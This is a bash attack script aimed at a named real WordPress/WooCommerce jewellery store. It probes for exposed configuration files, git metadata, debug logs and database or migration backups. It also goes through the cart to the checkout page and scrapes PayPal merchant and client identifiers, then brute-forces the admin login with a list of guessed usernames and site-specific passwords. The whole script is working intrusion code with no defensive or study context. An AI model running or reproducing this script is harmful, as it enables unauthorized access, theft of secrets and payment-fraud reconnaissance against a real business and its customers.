#!/bin/bash
set -x
exec >out.log 2>&1
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124 Safari/537.36'
B=https://www.jewelenvy.ca
CH='One moment'
tryp(){ local p="$1"; local f; f=$(mktemp); local c; c=$(curl -sS -k -m 22 -A "$UA" -o "$f" -w '%{http_code} %{size_download}' "$B/$p" 2>&1); if grep -qa "$CH" "$f"; then echo "$p => $c CHALLENGE"; else echo "$p => $c"; head -c 400 "$f"; echo; fi; rm -f "$f"; }
echo "=========== PROTECTED FILES (retry) ==========="
for p in wp-config.php wp-config.php.bak .git/config wp-content/debug.log wp-content/uploads/ readme.html; do sleep 2; tryp "$p"; done
echo "=========== AI1WM BACKUPS / SQL ==========="
for p in wp-content/ai1wm-backups/ wp-content/ai1wm-backups/backup.wpress wp-content/backups/ backup.sql db.sql jewelenvy.sql jewelenvy.sql.gz wp-content/uploads/ai1wm-backups/; do sleep 1; tryp "$p"; done
echo "=========== PRODUCT + CART + CHECKOUT PPCP ==========="
curl -sS -k -m 25 -A "$UA" "$B/shop/" -o shop.html 2>/dev/null
PID=$(grep -oE 'add-to-cart=[0-9]+|data-product_id="[0-9]+"|/product/[a-z0-9-]+/' shop.html | grep -oE '[0-9]+' | head -1)
echo "PID=$PID"
rm -f cj.txt
curl -sS -k -m 25 -A "$UA" -c cj.txt -b cj.txt -L "$B/?add-to-cart=$PID" -o add.html 2>/dev/null
echo "addsize=$(wc -c<add.html)"
curl -sS -k -m 25 -A "$UA" -c cj.txt -b cj.txt "$B/checkout/" -o co2.html 2>/dev/null
echo "cosz=$(wc -c<co2.html)"
grep -oaE 'client-id=[A-Za-z0-9_-]+|"clientId":"[^"]+"|"client_id":"[^"]+"|"merchant_id":"[^"]+"|"merchantId":"[^"]+"|"merchant-id":"[^"]+"|ppcpConfig|data-client-token[^>]{0,80}' co2.html | sort -u | head -30
grep -oaE 'ppcpConfig *= *\{.{0,900}' co2.html | head -c 3000
echo
echo "=========== WP LOGIN BRUTE ==========="
for u in JewelEnvyAdmin436634 admin jeweladmin jeadmin; do
 for pw in A22THS64KHCU4VQF 1261162857 jewelenvy JewelEnvy jewelenvy123 gillian Gillian password admin jeweladmin; do
  rm -f ck2.txt
  curl -sS -k -m 18 -A "$UA" -c ck2.txt "$B/wp-login.php" -o lp2.html 2>/dev/null
  code=$(curl -sS -k -m 18 -A "$UA" -b ck2.txt -c ck2.txt -o lo2.html -w '%{http_code} %{redirect_url}' --data-urlencode "log=$u" --data-urlencode "pwd=$pw" --data-urlencode "wp-submit=Log In" --data-urlencode "testcookie=1" "$B/wp-login.php" 2>&1)
  if grep -qa 'wordpress_logged_in' ck2.txt || ! grep -qaiE 'login_error|incorrect|Unknown username' lo2.html; then echo "HIT user=$u pw=$pw => $code"; fi
 done
 echo "(done $u)"
done
echo "=========== PPCP BOOT client_id ==========="
grep -oaE 'client-id|clientId|application_id|"live":{"client' boot.js 2>/dev/null | sort -u | head
echo "end $(date -u)"
